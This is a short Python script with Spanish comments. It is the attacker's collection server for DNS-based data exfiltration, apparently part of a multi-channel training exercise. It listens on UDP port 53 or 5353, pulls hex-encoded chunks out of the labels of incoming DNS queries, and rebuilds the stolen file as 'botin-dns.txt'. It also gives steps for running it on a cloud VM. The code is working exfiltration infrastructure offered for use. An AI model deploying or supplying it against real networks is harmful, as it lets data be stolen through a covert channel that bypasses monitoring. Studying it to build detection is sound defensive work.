#!/usr/bin/env python3
"""colector.py — el buzón del atacante (Canal 3)

Escucha consultas DNS, pesca los trozos escondidos en los nombres
y reconstruye el archivo completo.

En tu máquina:   python3 colector.py                 (puerto 5353)
En la VM de GCP: sudo PUERTO=53 python3 colector.py  (e2-micro, firewall UDP 53)
"""
import os
import socket

PUERTO = int(os.environ.get("PUERTO", "5353"))
trozos = {}

buzon = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
buzon.bind(("0.0.0.0", PUERTO))
print(f"[*] buzón escuchando en :{PUERTO} — esperando consultas…")

while True:
    paquete, origen = buzon.recvfrom(512)
    # El nombre consultado arranca en el byte 12: pares [largo][texto]…
    pos, etiquetas = 12, []
    try:
        while paquete[pos] != 0:
            largo = paquete[pos]
            etiquetas.append(paquete[pos + 1:pos + 1 + largo].decode())
            pos += 1 + largo
    except (IndexError, UnicodeDecodeError):
        continue

    if "salida" not in etiquetas:
        continue  # consulta ajena al ejercicio

    marca, resto = etiquetas[0], etiquetas[1]
    if marca == "ff":
        texto_hex = "".join(trozos[k] for k in sorted(trozos))
        contenido = bytes.fromhex(texto_hex)
        with open("botin-dns.txt", "wb") as f:
            f.write(contenido)
        print(f"\n[+] ARCHIVO RECONSTRUIDO desde {origen[0]}: {len(trozos)} trozos → botin-dns.txt")
        print("─" * 48)
        print(contenido.decode(errors="replace"))
        print("─" * 48)
        trozos.clear()
    else:
        trozos[int(marca)] = resto
        print(f"  · trozo {marca} ← {origen[0]}   ", end="\r")
